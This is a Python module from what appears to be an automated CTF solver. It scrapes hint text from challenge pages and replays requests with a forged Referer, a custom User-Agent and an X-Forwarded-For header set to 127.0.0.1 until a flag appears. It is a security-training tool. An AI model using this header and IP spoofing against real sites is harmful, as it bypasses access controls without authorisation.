# -*- coding: utf-8 -*-
"""模块: 请求头链 (HeaderChainScanner)。

请求头逐级校验题(Referer 来路 → 浏览器 UA → 本地 XFF): 页面提示文案
驱动, 每级从提示挖出要求的头值, 带上重放, 直到 flag(单一攻击点:
HTTP 请求头校验链)。
仅用于授权 CTF 比赛 / 教育练习靶场。
"""

from __future__ import annotations

import re
from typing import Dict, Optional
from urllib.parse import urljoin

import requests

from ..ctx import Ctx
from ..flags import find_flags

# 提示文案挖掘(纯函数, 单测覆盖):
#   referer 要求: It doesn't come from 'URL' / 请从 URL 跳转
#   UA 要求: use xxx browser / browser 关键词
#   本地要求: locally / 本地 / local
REFERER_HINT_RE = re.compile(
    r"(?:doesn'?t come from|come from|refer(?:er)?(?:\s*from)?)\s*['\"〕]?"
    r"(https?://[A-Za-z0-9.\-]+[A-Za-z0-9.\-/]*)", re.I)
# UA 要求: use xxx browser / use "xxx" browser(带引号变体)
UA_HINT_RE = re.compile(
    r'use\s+["\u201c\']?([A-Za-z0-9_.-]{2,24})["\u201d\']?\s+browser', re.I)
LOCAL_HINT_RE = re.compile(r"locally|from\s+local|本地|来自本地", re.I)
PLAIN_TEXT_RE = re.compile(r"<[^>]+>")

CHAINED_HEADERS = ["X-Forwarded-For", "X-Real-IP", "Client-IP"]


def header_hints(text: str) -> Dict[str, str]:
    """从页面提示挖请求头要求(单一功能: 头要求提取)。

    返回 {referer: url, ua: 词, local: '1'} 中命中的项。"""
    out: Dict[str, str] = {}
    m = REFERER_HINT_RE.search(text or "")
    if m:
        out["referer"] = m.group(1)
    m = UA_HINT_RE.search(text or "")
    if m:
        out["ua"] = m.group(1)
    if LOCAL_HINT_RE.search(text or ""):
        out["local"] = "1"
    return out


def strip_html(text: str) -> str:
    return PLAIN_TEXT_RE.sub(" ", text or "")


class HeaderChainScanner:
    name = "headerchain"
    label = "请求头链"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg

    def run(self) -> None:
        home = self.ctx.cached(self.cfg.url)
        if home is None:
            try:                      # read 爬取走 http 层不进缓存, 直接补抓
                home = self.ctx.get(self.cfg.url)
            except requests.RequestException:
                home = None
        text = strip_html(home.text if home is not None else "")
        targets: Dict[str, str] = {}      # URL -> 提示文本来源
        hints = header_hints(text)
        if hints:
            targets[self.cfg.url] = text
        # 链出的页面也扫(Secret.php 这类隐藏入口)
        for href in self._secret_links(home.text if home is not None else ""):
            u = urljoin(self.cfg.url, href)
            if u in targets:
                continue
            try:
                r = self.ctx.get(u)
            except requests.RequestException:
                continue
            if r is None:
                continue
            t = strip_html(r.text or "")
            self.ctx.feed(r.text or "", u)
            if header_hints(t):
                targets[u] = t
        for url, page_text in targets.items():
            if self.ctx.stopped:
                return
            self._chain(url, page_text)

    def _secret_links(self, html: str):
        """提示性隐藏链接(Secret/Flag/Admin 命名)。"""
        return re.findall(
            r"""href\s*=\s*["']([^"']*(?:[Ss]ecret|[Ff]lag|[Aa]dmin)[^"']*)["']""",
            html or "")[:4]

    def _chain(self, url: str, page_text: str) -> None:
        headers: Dict[str, str] = {}
        for _step in range(5):
            if self.ctx.stopped:
                return
            hints = header_hints(page_text)
            progressed = False
            if hints.get("referer") and "Referer" not in headers:
                headers["Referer"] = hints["referer"]
                progressed = True
            elif hints.get("ua") and "User-Agent" not in headers:
                headers["User-Agent"] = hints["ua"]
                progressed = True
            elif hints.get("local") and not any(
                    h in headers for h in CHAINED_HEADERS):
                headers["X-Forwarded-For"] = "127.0.0.1"
                progressed = True
            if not progressed:
                break
            r = self._send(url, headers)
            if r is None:
                return
            body = r.text or ""
            self.ctx.feed(body, f"headerchain {headers} @ {url}")
            found = find_flags(body, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"请求头链 {headers}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f"请求头链出 flag: {list(headers)} @ {url}",
                    payload=str(headers))
                return
            page_text = strip_html(body)

    def _send(self, url: str, headers: Dict[str, str]):
        try:
            return self.ctx.get(url, headers=headers)
        except requests.RequestException:
            return None
